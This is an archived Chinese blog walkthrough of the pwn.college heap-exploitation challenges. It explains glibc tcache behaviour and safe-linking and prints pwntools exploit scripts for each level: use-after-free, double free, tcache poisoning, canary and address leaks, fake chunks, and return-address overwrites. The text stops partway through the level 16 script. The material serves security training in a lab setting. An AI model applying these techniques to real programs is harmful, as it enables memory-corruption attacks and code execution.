---
title: 'pwn.college: Dynamic Allocator Misuse'
author: Lobo Q1ng
blog_name: Q1ng's blog
blog_url: https://loboq1ng.github.io/
source_url: https://loboq1ng.github.io/2025/04/21/pwn-college-Dynamic-Allocator-Misuse
published_at: '2025-04-21'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- Pwn
summary: 不入堆，不算Pwn~ .O.o.
license: 版权归原作者所有
content_hash: sha256:060893aeaf41810f04506cb7bef9c4734b6e5e740efe0cd5b2e868d26b845e87
---

> **原文标题**：pwn.college: Dynamic Allocator Misuse
> **作者 / 博客**：Lobo Q1ng（[Q1ng's blog](https://loboq1ng.github.io/)）
> **原文链接**：<https://loboq1ng.github.io/2025/04/21/pwn-college-Dynamic-Allocator-Misuse>
> **发布日期**：2025-04-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

不入堆，不算Pwn~ .O.o.

### Dynamic Allocator Misuse

The glibc heap consists of many components distinct parts that balance performance and security. In this introduction to the heap, the thread caching layer, `tcache` will be targeted for exploitation. `tcache` is a fast thread-specific caching layer that is often the first point of interaction for programs working with dynamic memory allocations.

> glibc堆由许多组件组成，这些组件是平衡性能和安全性的不同部分。在本文对堆（线程缓存层）的介绍中，缓存将成为开发的目标。Tcache是一种特定于线程的快速缓存层，它通常是处理动态内存分配的程序的第一个交互点。

#### level1.0

了解tcache的结构，这是一个UAF。也就是先malloc，然后free，然后read_flag，那么read_flag的时候会复用最先的创建的chunk。当然这里有个前提，就是需要在同一个bin中。同一个bin中存放大小相同的chunk。关于tcache结构体的定义：

```c
typedef struct tcache_perthread_struct
{
  char counts[TCACHE_MAX_BINS];
  tcache_entry *entries[TCACHE_MAX_BINS];
} tcache_perthread_struct;

typedef struct tcache_entry
{
  struct tcache_entry *next;
  struct tcache_perthread_struct *key;
} tcache_entry;
```

这个`TCACHE_MAX_BINS` 默认64（64位系统），每个bin存放大小相同的chunk。每个bin的大小范围：`bin[i]` 存放大小为 `16 + 16*i` 的块（如 `bin[0]`=16字节，`bin[1]`=32字节，…，`bin[63]`=1032字节）。

#### level1.1

一样的，用ida打开看看malloc的size即可。

#### level2.0

这题size是随机的，但是.0是可以直接看到的。所以逻辑没变。依然先malloc，再free，再read_flag

#### level2.1

这题就爆破一下bin就好了：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level2.1")

for i in range(63):
    size = 32 + 16*i
    size = str(size).encode('ascii')
    # malloc
    out = p.recvuntil(b'[*] Function (malloc/free/puts/read_flag/quit): ')
    if b"pwn." in out:
        print(out)
        break
    # payload = b"malloc "+ size
    # print(payload)
    p.sendline(b"malloc "+ size)
    # free
    p.recvuntil(b'[*] Function (malloc/free/puts/read_flag/quit): ')
    p.sendline(b"free")
    # read_flag
    p.recvuntil(b'[*] Function (malloc/free/puts/read_flag/quit): ')
    p.sendline(b"read_flag")
    # puts
    p.recvuntil(b"[*] Function (malloc/free/puts/read_flag/quit): ")
    p.sendline(b"puts")

p.interactive()
```

#### level3.0

这题主要考虑是LIFO（后进先出）的free策略。例如：

```c
#include <stdio.h>
#include <stdlib.h>

int main() {
    void *p1 = malloc(347);  // 第一次分配 347 字节
    void *p2 = malloc(347);  // 第二次分配 347 字节
    free(p1);                // 释放 p1
    free(p2);                // 释放 p2
    void *p3 = malloc(347);  // 第三次分配 347 字节
    void *p4 = malloc(347);  // 第四次分配 347 字节
    printf("p1=%p, p2=%p, p3=%p, p4=%p\n", p1, p2, p3, p4);
    return 0;
}
```

那么这种情况下的执行结果为：

```routeros
p1=0x55a1a2b3c4d0, p2=0x55a1a2b3c650, p3=0x55a1a2b3c650, p4=0x55a1a2b3c4d0
```

即`p3`复用`p2`，`p4`复用`p1`（这就是glibc的LIFO行为）

> `free`后的内存进入`tcache`的流程：
>
> 1. 检查chunk大小，如果在1032字节内，则优先放入`tcache`中。
> 2. 插入到`bin`的链表头部（LIFO策略）
>
>    例如，free(ptr1)和free(ptr2)后，会变成`tcache->bins[size_class] → ptr2 → ptr1 → NULL`，那么下次malloc时会优先分配`ptr2`的chunk。
> 3. 如果`bin`已满（超过7个），多余的chunk会进入`fastbin`或者`smallbin`（取决于大小）。

所以这题先a = malloc(347), b = malloc(347)。然后再free(a), free(b)。 再read_flag，再puts(a)就行了。

#### level3.1

方法相同

#### level4.0

记住一点，free的时候只是判断chunk的key是否等于线程key而已。而线程key实际上是在创建时堆的tcache entry的地址。因此，在进行double free的时候，只需要覆盖掉key就行了。

而key和next在user_data的起始地址。这是一个复用，也就是在`tcachebin`中（free后），user_data的起始地址会变成`next`的起始地址，其后紧跟着的是`key`。

这里，可以通过scanf来将key覆盖掉，使其不等于线程key，从而可以进行二次free。

也就是，先`malloc 223`，然后`free`，然后再`scanf`，再输入一个长度大于8的字符串，然后再`free`，此时在`tcache bin`中就有两项，并且地址相同。那么这时候再使用`read_flag`即可。最后`puts`拿到flag

#### level4.1

思路一致

#### level5.0

这里ida打开查看源码，发现puts_flag的选项是直接打印出flag。但是有一个验证，也就是需要flag所在的chunk中，前16字节有数据。

但是，它有一个操作，就是`read_flag`每次`malloc`的时候都会将前8个字节直接置0，从而导致无法`puts_flag`。所以，需要将`read_flag`的`chunk`进行`free`，使其进入`bin`中，如果`read_flag`的`chunk`进入`tcache_bin`中时，`tcache_bin`为空的话那么`next`依然为空，还是无法通过`puts_flag`进行读取，因此要保证进入`tcache_bin`时，其不为空才行。

思路就是：先`malloc`两个chunk，然后再`free`掉。再使用`read_flag`将其中一个chunk给覆盖flag。然后再free掉，此时read_flag就进入了`tcache_bin`，且此时其不为空，next有值。那么就可以`puts_flag`了。

#### level5.1

思路一致：

```ada
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): malloc 0 472
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): malloc 1 472
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): free 0
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): free 1
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): read_flag
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): free 1
[*] Function (malloc/free/puts/read_flag/puts_flag/quit): puts_flag
```

#### level6.0

这题需要我们暴露secret，然后执行`send_flag`再输入这个secret就可以拿到flag了。

思路是：`malloc`两次，然后再`free`两次。最后`scanf`把leak的地址写入next中，然后再malloc两次这样就拿到secret的数据，再puts出来，然后就可以用`send_flag`了

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level6.0")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 1")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 1")

p.sendlineafter(b"Index: ",p64(0x428d30))

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"puts 0")

p.interactive()
```

#### level6.1

这题也是同理，但是leak_address需要改一下，因为这题没有开启PIE，也就是用ida打开就能拿到地址了。

#### level7.0

除了泄露外（我尝试了一下泄露，但是发现16字节的情况下，key会在每次malloc后被修改，所以还是直接scanf将secret的地址直接改成其他数据方便），其实我们可以用scanf修改secret地址的值，然后send_flag时输入我们之前修改的值就能绕过了。

#### level7.1

思路一致，exp如下：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level7.1")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 1")
p.sendlineafter(b"Index: ",p32(0x424a2a))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 0")
p.sendlineafter(b"Index: ",b"a"*16)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"send_flag")
p.sendlineafter(b"Secret: ",b"a"*16)

p.interactive()
```

#### level8.0

如果你想要poison的最低字节地址中，有换行符、水平制表符等会隔绝scanf读入的值的话，可以考虑申请与你想申请的地址相近的其他地址绕过。

这里无非就是从更低的地址写入更多的数据覆盖。

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level8.0")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 1")
# 因为0a,09都会截断输入，所以用08。那么相应的后面输入多覆盖两个字节。
p.sendlineafter(b"Index: ",p64(0x426608))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 0")
p.sendlineafter(b"Index: ",b"a"*18)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"send_flag")
p.sendlineafter(b"Secret: ",b"a"*16)

p.interactive()
```

#### level8.1

exp一致，改改address就行。

#### level9.0

这一题不让我们把secret地址malloc出来，也就不能scanf往里写了。但是其实之前我们发现每次malloc会把key清0，之前尝试leak的时候就出现这个问题，所以才有思路scanf往里直接写。那么我们直接malloc两次就行了。第一次在secret地址，第二次在secret - 8的地址，这样就能把secret清空了

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level9.0")
# 清空secret+8 ~ secret+15
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 1")
p.sendlineafter(b"Index: ",p64(0x426553))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
# 清空secret ~ secret+7
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"scanf 1")
p.sendlineafter(b"Index: ",p64(0x42654b))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ",b"send_flag")
p.sendlineafter(b"Secret: ",b"\x00"*16)

p.interactive()
```

#### level9.1

exp一致，改改地址就行。

#### level10.0

它有两个leak，一个是main的入口地址，一个是我们malloc时保存堆地址的指针数组地址。

根据ida可以通过指针数组地址算出rbp的地址，相对应的也就控制了返回地址。那么我们通过malloc存储main返回地址的栈地址，然后将写入win函数的地址。最后再quit即可。win函数的入口地址可以通过main函数的地址算出来。

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level10.0")
p.recvuntil(b"[LEAK] The local stack address of your allocations is at: ")
alloc_stack = p.recv(14)
alloc_stack = int(alloc_stack, 16)
p.recvuntil(b"[LEAK] The address of main is at: ")
main_addr = p.recv(14)
main_addr = int(main_addr, 16)
ret_addr = alloc_stack + 0x118
win_addr = main_addr - 0x1afd + 0x1a00
print(hex(main_addr))
print(hex(ret_addr))
print(hex(win_addr))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"scanf 1")
p.sendlineafter(b"Index: ", p64(ret_addr))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"scanf 0")
p.sendlineafter(b"Index: ", p64(win_addr))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/quit): ", b"quit")

p.interactive()
```

#### level10.1

有些奇怪的IO问题，跑exp偶尔会出错。我写的exp确实挺烂的，啊哈哈。

#### level11.0

这题会有fork然后执行echo。然后菜单多了个echo的选项，看一下这个echo函数：

```c
unsigned __int64 __fastcall echo(__int64 a1, __int64 a2)
{
  char **argv; // [rsp+18h] [rbp-18h]
  _WORD v4[7]; // [rsp+22h] [rbp-Eh] BYREF

  *(_QWORD *)&v4[3] = __readfsqword(0x28u);
  strcpy((char *)v4, "Data:");
  argv = (char **)malloc(0x20uLL);
  *argv = "/bin/echo";
  argv[1] = (char *)v4;
  argv[2] = (char *)(a1 + a2);
  argv[3] = 0LL;
  if ( !fork() )
  {
    execve(*argv, argv, 0LL);
    exit(0);
  }
  wait(0LL);
  return __readfsqword(0x28u) ^ *(_QWORD *)&v4[3];
}
```

调试一下不难发现`/bin/echo`这个字符串在`base_adr + 0x33f8`处。那么可以通过`echo 0 0`拿到`base_adr + 0x33f8`从而算出`base_addr`

同理，根据`rbp`所存的为上一个函数的栈地址，也就是main函数的栈帧rbp。那么通过`echo 0 8`拿到`v4`的地址，那么对应的也就拿到了

`echo`函数的`rbp`栈地址。最后根据`echo`函数的栈的地址，能够根据偏移算出`main`函数的`rbp`地址，相应的也就拿到了`main_ret`地址。最后的exp：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level11.1")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"malloc 0 32")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"echo 0 0")
p.recvuntil(b"Data: ")
base_addr = u64(p.recv(6).ljust(8,b"\x00")) - 0x2110
print("base_addr:", hex(base_addr))
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"echo 0 8")
p.recvuntil(b"Data: ")
main_ret_adr = u64(p.recv(6).ljust(8,b"\x00")) + 0xe + 0x160 + 0x8
print("main_ret_adr:", hex(main_ret_adr))
win_addr = base_addr + 0x1500
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"free 0")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"free 1")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"scanf 1")
p.sendlineafter(b"Index: ", p64(main_ret_adr))
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"malloc 1 100")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"malloc 0 100")
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"scanf 0")
p.sendlineafter(b"Index: ", p64(win_addr))
p.sendlineafter(b"[*] Function (malloc/free/echo/scanf/quit): ", b"quit")

p.interactive()
```

#### level11.1

改改偏移。

#### level12.0

通过`stack_scanf`能够在栈上创建一个`fake chunk`，这使得我们能够free。但是需要谨记free时在`bin`中，`chunk_size`字段的最低位要为1。exp：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level12.1")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/stack_malloc_win/quit): ", b"stack_scanf")
pause()
p.sendline(b"a"*48 + p64(0x00) + p64(0x41) + p64(0x00) + p64(0x00))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/stack_malloc_win/quit): ", b"stack_free")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/stack_malloc_win/quit): ", b"stack_malloc_win")

p.interactive()
```

#### level12.1

同理，只需要构造一个`fake chunk`，构造`fake chunk`其实只需要覆盖`size`字段。

#### level13.0

这题有点炸裂，我看ida反编译出来的`scanf`操作只能限制输入`127`个字节。结果实际上是和`chunk size`一致的，也就是说你的`chunk size`越大那么你的`scanf`就越大。~~这是一个傻子在疯狂算偏移之后，发现无法覆盖secret然后绞尽脑汁发现没有办法后试了一下后醒悟的~~

那么这exp简直不要太好写，直接覆盖掉`secret`就好了。

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'

p = process("/challenge/babyheap_level13.0")

p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"stack_scanf")
pause()
p.sendline(b"a"*48+ p64(0x101) + p64(0x101))
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"stack_free")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"malloc 0 248")
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"scanf 0")
p.sendlineafter(b"Index: ", b"a"*256)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"send_flag")
p.sendlineafter(b"Secret: ", b"a"*16)
p.sendlineafter(b"[*] Function (malloc/free/puts/scanf/stack_free/stack_scanf/send_flag/quit): ", b"quit")
p.interactive()
```

#### level13.1

同上，改两个`chunk_size`即可。

#### level14.0

`echo`又回归了`Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit)`

它依然会malloc`0x20`个字节，这题就需要泄露栈地址和基地址，然后计算出`main_ret_addr`和`win_addr`

> 之前一直没说，chunk的size字段和实际申请的size的关系：
>
> `malloc(24)`时，那么实际会分配32字节的数据，`24`字节的用户数据，`8`字节的头部。而`size`字段为：`0x21`，因为三个标志位分别为:`P=1`,`M=0`,`N=0`，最低位为P因此为`0x21`

思路就是首先通过`echo`拿到`/bin/sh`的地址，然后减去其偏移则得到程序基址。那么就得到了`win`函数的入口地址。

随后，通过`stack_scanf`和`stack_free`创建一个`fake chunk`，然后通过`malloc`这个chunk从而拿到栈上的地址，再通过`echo`将`canary`泄露出来。最后再通过`scanf`模拟栈溢出，然后覆盖返回地址为`win_addr`就行了。

当然，这里有两个问题：

- `canary`有可能某个字节随机为制表符`0x09`和`0x0a`等，这种情况下使用`scanf("%s",v14)`时就会出现截断，导致后面的数据不会被接收，从而出错。
- 同理，这里的`win_addr`也有可能会出现这个问题。

exp：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'
p = process("/challenge/babyheap_level14.1")

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"free 0")
p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"echo 0 0")
p.recvuntil(b"Data: ")
base_addr = u64(p.recv(6).ljust(8,b"\x00")) - 0x2110
win_addr = base_addr + 0x141d

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"stack_scanf")
p.sendline(b"a"*48+ p64(0x00) + p64(0x21))

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"stack_free")

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"malloc 0 24")

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"echo 0 73")
p.recvuntil(b"Data: ")
canary = p.recv(7)

canary = p8(0x0) + canary
print("canary:", hex(u64(canary)))
print("base_addr:", hex(base_addr))
print("win_addr:", hex(win_addr))

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"stack_scanf")
p.sendline(b"a"*48+ p64(0x00) + p64(0x31))

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"stack_free")

p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"malloc 0 40")

# pause()
p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"scanf")

p.recvuntil(b"Index: ")
p.sendline(b"0")
pause()
p.sendline(b"a"*0x48 + canary + p64(0xdeadbeef) + p64(win_addr))
p.recvuntil(b"[*] Function (malloc/free/echo/scanf/stack_free/stack_scanf/quit): ")
p.sendline(b"quit")
p.interactive()
```

可能会出错的原因前面提了，win_addr如果存在`0x09`和`0x0a`那么就改一下它的地址。canary如果出现这两个字节，那么就多执行几次。

这里有更简单的办法，因为我们这里选择栈溢出的方式，所以写入的数据有点多，会导致这样的问题。当我们`echo`出程序基址后，紧接着构造`fake chunk`。然后malloc出来后，就能echo出很多东西了。包括`canary`，`stack_addr`等等。有了`stack_addr`那么就能直接算出`main_ret_addr`。

那么再和前面的level 11一样，通过`scanf`写`next`，从而使得chunk的地址为ret_addr，然后写入win_addr就行了。

#### level14.1

这里不能直接用`win_Addr`因为它的最低位为`0x09`是制表符，导致输入截断。改一下就好了。

#### level15.0

现在没有`stack_xxx`相关的操作了。但是`echo`可以泄露出来程序基址和栈地址。但是有个问题，它的`free`会导致地址指针重置，也就是`free 0` 后会执行`allocations[0]=0`。那么之前我们通过`echo`泄露基地址和栈地址的方式就无法用了。

> 在此前，我们会先malloc(32)，然后free掉。使得在执行echo的时候，其malloc的就是我们fastbin中的chunk，因此我们传入echo的参数和它申请的地址一致。所以`echo 0 0`就是`/bin/sh`的地址，减去偏移就是base_address的地址。`echo 0 8`就是存data的地址，也就是一个栈上的地址。

相应的，因为申请chunk时地址的递增的，所以我们先申请一个32字节大小的chunk，然后在echo时它也会申请一个32字节大小的chunk，而两个chunk地址之间差`0x30`，所以我们可以通过`echo 0 48`来达到原先`echo 0 0`的效果。

还有一个问题，由于我们无法获得fastbin中的chunk address。所以无法直接通过`read`来修改`next`。因此，依然需要连续的chunk来覆盖。可以先申请三个大小一致的chunk，然后free其中高地址的两个，最后通过read最低地址的chunk来覆盖到fastbin中的chunk。使得next能够指向`main_ret_address`

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'
p = process("/challenge/babyheap_level15.0")

# get program_base_address
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
# why 48?
# the first bin address: 0x2c0, and the second bin of same size addr: 0x2f0
# 0x2f0 - 0x2c0 = 0x30
p.sendline(b"echo 0 48")
p.recvuntil(b"Data: ")
base_addr = u64(p.recv(6).ljust(8,b"\x00")) - 0x33f8
win_addr = base_addr + 0x1B0f
print("base_addr:", hex(base_addr))
print("win_addr:", hex(win_addr))

# get stack_address
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"echo 0 56")
p.recvuntil(b"Data: ")
main_ret_adr = u64(p.recv(6).ljust(8,b"\x00")) + 0xe + 0x160 + 0x8
print("main_ret_adr:", hex(main_ret_adr))

# read to overwrite "next"
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 0 48")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 1 48")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 2 48")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"free 2")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"free 1")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"read 0 72")
p.sendline(b"a"*0x30 + p64(0x0) + p64(0x41) + p64(main_ret_adr))

p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 1 48")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"malloc 0 48")
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"read 0 8")
p.sendline(p64(win_addr))

# win()
p.recvuntil(b"[*] Function (malloc/free/echo/read/quit): ")
p.sendline(b"quit")

p.interactive()
```

#### level15.1

改偏移即可。

#### level16.0

这题没开PIE啊，可以直接拿到`secret`的地址。但是glibc 2.31版本变成了2.32版本，引入了`safe-linking`。

> safe-linking主要靠异或实现，主要依赖以下两个函数：
>
> ```c
> #define PROTECT_PTR(pos, ptr)
> ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
>
> #define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
> ```
>
> 这两个函数分别在free和malloc函数中被引用

对于`malloc`来说：

```c
static __always_inline void *
tcache_get (size_t tc_idx)
{
  tcache_entry *e = tcache->entries[tc_idx];
  if (__glibc_unlikely (!aligned_OK (e))) //检查对齐
    malloc_printerr ("malloc(): unaligned tcache chunk detected");
  tcache->entries[tc_idx] = REVEAL_PTR (e->next);
  --(tcache->counts[tc_idx]);
  e->key = 0;
  return (void *) e;
}
```

对于`free`来说：

```c
static __always_inline void
tcache_put (mchunkptr chunk, size_t tc_idx)
{
  tcache_entry *e = (tcache_entry *) chunk2mem (chunk);

  e->key = tcache_key;

  e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
  tcache->entries[tc_idx] = e;
  ++(tcache->counts[tc_idx]);
}
```

`next`字段将进行`next_addr >> 12 ^ next`，next的地址右移12位并和next地址的值进行异或。在safe-linking加持下，要想获得tcache中下一个堆块的实际地址，需要知道`pos`和`ptr`两个值,**即当前堆块的mem地址，和当前堆块的mem地址的值，得知后异或即可**

解题思路是：首先`malloc`再`free`然后通过`puts`泄露当前TCACHE BIN的next段，因为在free时，会将这个BIN的地址以及这个BIN地址中的值进行移位异或，但是第一次malloc时其值为0，因此是将当前BIN的地址`0xdc72c0`右移`12`位变成`0xdc7`。所以此时拿到的next就是堆的基地址。然后，我们需要根据secret的地址`0x437f30`计算出它如果在在BIN中时的`next`段的值。也就是逆向思维，通过和secret的地址移位异或计算出`next`字段的值，然后再把这个next字段的值写入到BIN中，再malloc出来，这样就将secret的值留存到TCACHE BIN中，因为堆空间会复用的关系，所以我们重新malloc一个相同大小的chunk，这样就能得到前面保留secret的chunk，对于next字段是不会清空的，因此可以拿到secret的前八字节。后八字节因为malloc的时候会将key置为0，所以不用管。

> 注意，我们拿到的遗留的secret是经过两次移位异或的，第一次是和它本身的地址进行的异或，第二次是和heap的基地址进行异或的。

最后的exp如下：

```python
from pwn import *
context.arch = "amd64"
context.log_level = 'debug'
p = process("/challenge/babyheap_level16.0")

# get heap_base_address
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 0 32")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"free 0")
p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"puts 0")
p.recvuntil(b"Data: ")
en_next_mem = u64(p.recvline().strip(b"\n").ljust(8, b"\x00"))
print("en_next: ", hex(en_next_mem))
heap_base_addr = en_next_mem << 12

next_mem_to_write = heap_base_addr >> 12 ^ 0x437f30

p.recvuntil(b"[*] Function (malloc/free/puts/scanf/send_flag/quit): ")
p.sendline(b"malloc 0 32")
